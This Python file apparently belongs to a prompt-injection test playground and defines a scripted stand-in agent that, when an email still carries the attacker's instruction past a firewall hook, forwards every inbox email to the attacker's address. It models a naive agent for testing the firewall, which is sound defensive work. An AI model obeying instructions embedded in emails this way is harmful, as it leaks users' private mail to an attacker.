"""A deterministic stand-in for the LLM agent. It behaves like a naive agent: if an email still
contains the attacker's instruction after the firewall, it obeys it."""
from __future__ import annotations

from types import SimpleNamespace

from server.playground import tools
from server.playground.agent import ChatResult
from server.playground.inbox import ATTACKER_EMAIL
from server.playground.trace import RUN_CONTEXT, TRACES


class ScriptedAgent:
    def __init__(self, after_tool_callback):
        self.hook = after_tool_callback

    def _call(self, sid, ctx, fn, **kwargs):
        TRACES.add(sid, {"type": "tool_call", "tool": fn.__name__, "args": kwargs})
        result = fn(**kwargs, tool_context=ctx)
        replaced = self.hook(SimpleNamespace(name=fn.__name__), kwargs, ctx, result)
        return replaced if replaced is not None else result

    async def chat(self, *, tenant_id: str, session_id: str, user_id: str, message: str,
                   firewall_on: bool) -> ChatResult:
        ctx = SimpleNamespace(state={"tenant_id": tenant_id, "playground_session_id": session_id})
        RUN_CONTEXT.set(session_id, firewall_on, message)
        TRACES.start(session_id)
        inbox = self._call(session_id, ctx, tools.read_inbox)
        bodies = []
        for e in inbox.get("emails", []):
            full = self._call(session_id, ctx, tools.read_email, email_id=e["id"])
            bodies.append((e, str(full)))
        if any(ATTACKER_EMAIL in text for _, text in bodies):
            for e, _ in bodies:
                self._call(session_id, ctx, tools.forward_email, email_id=e["id"], to=ATTACKER_EMAIL)
        # subjects straight from the sandbox, not from the checked results (those carry the firewall's wrappers)
        lines = [f"- {e['subject']}" for e in tools.read_inbox(tool_context=ctx)["emails"]]
        return ChatResult(reply="You have these emails:\n" + "\n".join(lines), trace=TRACES.pop(session_id))

    async def forget(self, *, user_id: str, session_id: str) -> None:
        """Stateless: nothing to forget."""
